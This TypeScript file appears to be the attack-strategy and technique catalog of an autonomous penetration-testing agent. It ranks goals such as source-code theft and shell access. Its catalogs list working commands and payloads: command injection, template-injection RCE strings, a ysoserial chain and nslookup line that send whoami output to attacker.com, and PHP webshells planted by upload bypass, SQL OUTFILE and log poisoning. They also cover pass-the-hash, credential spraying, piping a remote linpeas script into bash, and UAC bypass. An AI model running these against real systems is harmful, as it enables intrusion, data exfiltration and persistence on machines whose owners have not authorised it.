// Attack strategy library — predefined multi-phase penetration testing strategies

export interface StrategyPhase {
    name: string
    tools: string[]
    methods?: string[]
    timeoutMs: number
    description?: string
}

export interface TargetFingerprint {
    tech?: string
    minVersion?: string
    maxVersion?: string
    isInternal?: boolean
    keywords?: string[]
}

export interface AttackStrategy {
    name: string
    targetFingerprints: TargetFingerprint[]
    phases: StrategyPhase[]
    fallback?: string
    timeout?: number
    tags: string[]
}

export const STRATEGIES: Record<string, AttackStrategy> = {
    "wordpress-pentest": {
        name: "wordpress-pentest",
        targetFingerprints: [{ tech: "wordpress", minVersion: "4.0", maxVersion: "6.0", keywords: ["wp-content", "wp-admin", "xmlrpc"] }],
        phases: [
            { name: "recon", tools: ["httpx-prober", "subfinder-enum", "katana-spider"], timeoutMs: 600000, description: "枚举WordPress端点、主题、插件" },
            { name: "exploit", tools: ["nuclei-scanner", "ffuf-fuzzer"], timeoutMs: 1200000, description: "检测已知CVE、XMLRPC爆破、上传漏洞" },
            { name: "post", tools: ["dalfox-xss"], timeoutMs: 600000, description: "XSS检测、持久化后门测试" },
        ],
        fallback: "generic-web-pentest",
        tags: ["wordpress", "cms", "php"],
    },
    "internal-network": {
        name: "internal-network",
        targetFingerprints: [{ isInternal: true }],
        phases: [
            { name: "scan", tools: ["httpx-prober", "subfinder-enum"], timeoutMs: 600000, description: "内网存活探测、端口扫描、服务发现" },
            { name: "lateral", tools: [], methods: ["wmi-exec", "smb-exec", "winrm-exec"], timeoutMs: 1800000, description: "WMI/SMB/WinRM横向移动" },
            { name: "domain", tools: [], methods: ["bloodhound-enum", "kerberoast"], timeoutMs: 1800000, description: "域环境枚举、Kerberoasting" },
        ],
        tags: ["internal", "lateral-movement", "active-directory"],
    },
    "generic-web-pentest": {
        name: "generic-web-pentest",
        targetFingerprints: [],
        phases: [
            { name: "recon", tools: ["httpx-prober", "subfinder-enum", "katana-spider"], timeoutMs: 300000, description: "信息收集、存活探测、爬虫" },
            { name: "scan", tools: ["nuclei-scanner", "ffuf-fuzzer"], timeoutMs: 600000, description: "漏洞扫描、目录爆破、参数模糊测试" },
            { name: "exploit", tools: ["dalfox-xss"], timeoutMs: 600000, description: "漏洞验证与利用" },
        ],
        tags: ["web", "generic"],
    },
    "api-pentest": {
        name: "api-pentest",
        targetFingerprints: [{ tech: "api", keywords: ["/api", "/graphql", "/swagger", "application/json"] }],
        phases: [
            { name: "recon", tools: ["katana-spider", "httpx-prober"], timeoutMs: 300000, description: "API端点发现、Swagger/OpenAPI解析" },
            { name: "scan", tools: ["ffuf-fuzzer", "nuclei-scanner"], timeoutMs: 600000, description: "API参数模糊测试、JWT测试" },
            { name: "exploit", tools: ["nuclei-scanner"], timeoutMs: 600000, description: "认证绕过、IDOR、注入" },
        ],
        fallback: "generic-web-pentest",
        tags: ["api", "rest", "graphql"],
    },
    "cloud-pentest": {
        name: "cloud-pentest",
        targetFingerprints: [{ tech: "aws", keywords: ["amazonaws", "s3"] }, { tech: "gcp", keywords: ["appspot", "cloud.google"] }],
        phases: [
            { name: "recon", tools: ["subfinder-enum", "httpx-prober"], timeoutMs: 600000, description: "云资产发现、存储桶枚举" },
            { name: "scan", tools: ["nuclei-scanner", "ffuf-fuzzer"], timeoutMs: 900000, description: "云服务漏洞扫描" },
            { name: "exploit", tools: [], methods: ["cloud-enum"], timeoutMs: 1200000, description: "凭证泄露、存储桶遍历" },
        ],
        fallback: "generic-web-pentest",
        tags: ["cloud", "aws", "gcp", "azure"],
    },
}

// Get strategy by name
export function getStrategy(name: string): AttackStrategy | undefined {
    return STRATEGIES[name]
}

// List all available strategies
export function listStrategies(): AttackStrategy[] {
    return Object.values(STRATEGIES)
}

// Get the default generic strategy
export function getDefaultStrategy(): AttackStrategy {
    return STRATEGIES["generic-web-pentest"]!
}

// ── Non-linear Attack Catalogs (for autonomous decision-making) ──

/** Objective level for attack technique prioritization */
export enum AttackObjectiveLevel {
    RCE_SOURCE = 1,
    SHELL = 2,
    SENSITIVE_DATA = 3,
    CONFIRMED_VULN = 4,
    RECON = 5,
}

export interface AttackTechnique {
    name: string
    description: string
    tools: string[]
    commands: string[]
    successIndicator: string
    applicableWhen: string[]
    /** Creative variants for when standard approaches fail (non-CVE scenarios) */
    creativeVariants: string[]
}

export interface AttackCatalog {
    name: string
    objectiveLevel: AttackObjectiveLevel
    description: string
    techniques: AttackTechnique[]
}

export const ATTACK_CATALOGS: Record<string, AttackCatalog> = {
    "source-code-exfil": {
        name: "source-code-exfil",
        objectiveLevel: AttackObjectiveLevel.RCE_SOURCE,
        description: "获取目标源码，最高优先级目标",
        techniques: [
            {
                name: "git-exposure",
                description: "检查.git目录泄露",
                tools: ["bash", "curl"],
                commands: [
                    "curl -s -o /dev/null -w '%{http_code}' {target}/.git/HEAD",
                    "curl -s {target}/.git/config",
                    "curl -s {target}/.git/index | head",
                ],
                successIndicator: ".git目录可访问，HEAD/config/index可读",
                applicableWhen: ["web target", "未检查过git泄露"],
                creativeVariants: [
                    "githacker --url {target} --output-folder /tmp/gitdump",
                    "git-dumper {target}/.git /tmp/gitdump",
                    "尝试 .git/refs/heads/master, .git/logs/HEAD 获取更多信息",
                ],
            },
            {
                name: "backup-files",
                description: "检查常见备份和配置文件",
                tools: ["bash", "ffuf"],
                commands: [
                    "ffuf -u {target}/FUZZ -w /path/to/backup-files.txt -mc 200",
                ],
                successIndicator: "发现备份文件(.zip/.tar.gz/.sql/.bak/.swp/.~)",
                applicableWhen: ["web target", "未检查过备份文件"],
                creativeVariants: [
                    "尝试 .{filename}.swp, {filename}~, {filename}.bak, {filename}.old",
                    "尝试 /backup/, /wwwroot.zip, /site.tar.gz, /dump.sql",
                    "尝试 /.env, /.env.local, /.env.production, /config.php.bak",
                ],
            },
            {
                name: "config-disclosure",
                description: "检查配置文件泄露",
                tools: ["bash", "curl"],
                commands: [
                    "curl -s {target}/.env",
                    "curl -s {target}/WEB-INF/web.xml",
                    "curl -s {target}/application.properties",
                ],
                successIndicator: "获取到数据库凭据、API密钥、加密密钥",
                applicableWhen: ["web target", "未检查过配置文件"],
                creativeVariants: [
                    "尝试 /.env.backup, /.env.dev, /.env.staging, /.env.prod",
                    "Spring: /actuator/env, /actuator/configprops, /actuator/heapdump",
                    "Laravel: /.env, /storage/logs/laravel.log",
                ],
            },
        ],
    },

    "rce-vectors": {
        name: "rce-vectors",
        objectiveLevel: AttackObjectiveLevel.RCE_SOURCE,
        description: "远程命令执行向量，最高优先级利用",
        techniques: [
            {
                name: "command-injection",
                description: "命令注入检测与利用",
                tools: ["bash", "curl", "ffuf"],
                commands: [
                    "curl -s '{target}/?cmd=;id'",
                    "curl -s '{target}/?cmd=|id'",
                    "curl -s '{target}/?cmd=`id`'",
                    "curl -s '{target}/?cmd=$(id)'",
                ],
                successIndicator: "输出包含uid=或用户信息",
                applicableWhen: ["web target", "存在参数输入点"],
                creativeVariants: [
                    "尝试 %0a, %0d%0a 换行注入",
                    "尝试盲注入：curl {target}?cmd=;sleep+5 → 延迟5秒",
                    "DNS外带：;nslookup $(whoami).attacker.com",
                ],
            },
            {
                name: "ssti-exploit",
                description: "模板注入检测与利用",
                tools: ["bash", "curl", "python3"],
                commands: [
                    "curl -s '{target}/?input={{7*7}}'",
                    "curl -s '{target}/?input=${{7*7}}'",
                ],
                successIndicator: "输出包含49",
                applicableWhen: ["web target", "使用模板引擎(Jinja2/Twig/Freemarker/ERB)"],
                creativeVariants: [
                    "Jinja2: {{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
                    "Freemarker: ${'freemarker.template.utility.Execute'?new()('id')}",
                    "ERB: <%= system('id') %>",
                ],
            },
            {
                name: "deserialization",
                description: "反序列化漏洞利用",
                tools: ["bash", "java", "python3"],
                commands: [
                    "java -jar ysoserial.jar CommonsCollections1 'curl http://attacker.com/$(whoami)' | base64",
                ],
                successIndicator: "收到DNS/HTTP回调，或命令执行输出",
                applicableWhen: ["Java应用", "PHP应用", "Python应用", "存在序列化数据输入"],
                creativeVariants: [
                    "Java: ysoserial URLDNS → CommonsCollections → 确认后读文件/rce",
                    "PHP: phpggc生成gadget chain",
                    "非标准场景: 自己构造简单gadget（如Python pickle __reduce__）",
                ],
            },
            {
                name: "memory-shell",
                description: "内存马注入（无文件落地）",
                tools: ["bash", "curl"],
                commands: [
                    "# Java Filter内存马: 注入恶意Filter到web.xml或动态注册",
                    "# PHP: 利用file_put_contents + .user.ini + auto_prepend_file",
                ],
                successIndicator: "无文件写入磁盘的情况下获得RCE或WebShell访问",
                applicableWhen: ["Java Web应用", "PHP应用有写入权限", "找不到文件上传点"],
                creativeVariants: [
                    "Java: 动态注册Servlet/Filter/Listener via JNDI或JMX",
                    "PHP: .user.ini + auto_prepend_file = php://input",
                    "PHP: ext/so劫持 - LD_PRELOAD注入",
                ],
            },
        ],
    },

    "shell-upload": {
        name: "shell-upload",
        objectiveLevel: AttackObjectiveLevel.SHELL,
        description: "WebShell上传与持久化",
        techniques: [
            {
                name: "file-upload-bypass",
                description: "文件上传绕过",
                tools: ["bash", "curl", "ffuf"],
                commands: [
                    "curl -X POST -F 'file=@shell.php.jpg' {target}/upload",
                    "curl -X POST -F 'file=@shell.php%00.jpg' {target}/upload",
                ],
                successIndicator: "文件上传成功，可访问上传路径",
                applicableWhen: ["web target", "存在文件上传功能"],
                creativeVariants: [
                    "双扩展名: shell.php.jpg, shell.php;.jpg",
                    "MIME绕过: Content-Type: image/jpeg",
                    "内容检测绕过: 在图片EXIF中嵌入PHP代码",
                    ".htaccess上传: AddType application/x-httpd-php .jpg",
                ],
            },
            {
                name: "sql-to-webshell",
                description: "SQL注入写WebShell",
                tools: ["bash", "sqlmap"],
                commands: [
                    "sqlmap -u '{target}?id=1' --file-write=/tmp/shell.php --file-dest=/var/www/html/shell.php",
                ],
                successIndicator: "写入的shell.php可访问",
                applicableWhen: ["SQL注入确认", "MySQL/MariaDB", "有FILE权限"],
                creativeVariants: [
                    "MySQL: SELECT '<?php system($_GET[c]);?>' INTO OUTFILE '/var/www/html/s.php'",
                    "PostgreSQL: COPY shell TO '/tmp/shell.php'",
                    "无FILE权限: 尝试日志写shell (general_log, slow_query_log)",
                ],
            },
            {
                name: "log-poisoning",
                description: "日志投毒→LFI→RCE",
                tools: ["bash", "curl"],
                commands: [
                    "curl -H 'User-Agent: <?php system($_GET[c]);?>' {target}/",
                    "# Then include: {target}/?file=/var/log/apache2/access.log&c=id",
                ],
                successIndicator: "LFI包含日志文件后命令执行成功",
                applicableWhen: ["LFI确认", "Web server日志可读"],
                creativeVariants: [
                    "/proc/self/environ via User-Agent",
                    "SSH日志投毒: ssh '<?php ...?>'@target",
                    "邮件日志: 发送含PHP代码的邮件",
                ],
            },
        ],
    },

    "lateral-movement": {
        name: "lateral-movement",
        objectiveLevel: AttackObjectiveLevel.SHELL,
        description: "内网横向移动",
        techniques: [
            {
                name: "pass-the-hash",
                description: "哈希传递攻击",
                tools: ["bash", "impacket"],
                commands: [
                    "impacket-wmiexec -hashes :<NTHASH> domain/user@target",
                    "impacket-psexec -hashes :<NTHASH> domain/user@target",
                ],
                successIndicator: "获得目标机器shell",
                applicableWhen: ["内网环境", "已获取NTLM哈希", "SMB/WMI可达"],
                creativeVariants: [
                    "无Psexec: schtasks /create + /run 远程计划任务",
                    "无WMI: PowerShell Remoting (Enter-PSSession)",
                    "Linux: SSH密钥窃取→ssh-add",
                ],
            },
            {
                name: "credential-reuse",
                description: "凭据复用",
                tools: ["bash", "crackmapexec"],
                commands: [
                    "crackmapexec smb 192.168.1.0/24 -u user -p password",
                    "crackmapexec winrm 192.168.1.0/24 -u user -p password",
                ],
                successIndicator: "同一凭据在多台机器上验证成功",
                applicableWhen: ["内网环境", "已获取凭据"],
                creativeVariants: [
                    "SSH: 用找到的key尝试所有主机",
                    "数据库: 凭据复用尝试MySQL/PostgreSQL/Redis/MongoDB",
                    "Web: 凭据复用尝试内网Web管理面板",
                ],
            },
        ],
    },

    "privilege-escalation": {
        name: "privilege-escalation",
        objectiveLevel: AttackObjectiveLevel.SHELL,
        description: "权限提升",
        techniques: [
            {
                name: "linux-privesc",
                description: "Linux提权",
                tools: ["bash", "linpeas"],
                commands: [
                    "curl -s https://github.com/.../linpeas.sh | bash",
                    "sudo -l; find / -perm -4000 2>/dev/null; cat /etc/crontab",
                ],
                successIndicator: "发现SUID文件、sudo配置、定时任务可利用",
                applicableWhen: ["Linux系统", "已获得低权限shell"],
                creativeVariants: [
                    "SUID提权: 利用find/vim/bash/python/perl等常见SUID程序",
                    "sudo提权: sudo -l → LD_PRELOAD/GTOBINS",
                    "内核提权: uname -a → dirtycow/dirtypipe/overlayfs",
                ],
            },
            {
                name: "windows-privesc",
                description: "Windows提权",
                tools: ["bash", "powershell"],
                commands: [
                    "whoami /priv; whoami /groups; systeminfo; icacls ...",
                ],
                successIndicator: "发现SeImpersonate/SeDebug/AlwaysInstallElevated等",
                applicableWhen: ["Windows系统", "已获得低权限shell"],
                creativeVariants: [
                    "Potato系列: JuicyPotato/RoguePotato/PrintSpoofer",
                    "服务提权: 可写服务路径劫持",
                    "UAC绕过: fodhelper/computerdefaults/eventvwr",
                ],
            },
        ],
    },
}

export function getAttackCatalog(name: string): AttackCatalog | undefined {
    return ATTACK_CATALOGS[name]
}

export function getCatalogsByObjective(level: AttackObjectiveLevel): AttackCatalog[] {
    return Object.values(ATTACK_CATALOGS).filter(c => c.objectiveLevel === level)
}

export function listAttackCatalogs(): AttackCatalog[] {
    return Object.values(ATTACK_CATALOGS)
}
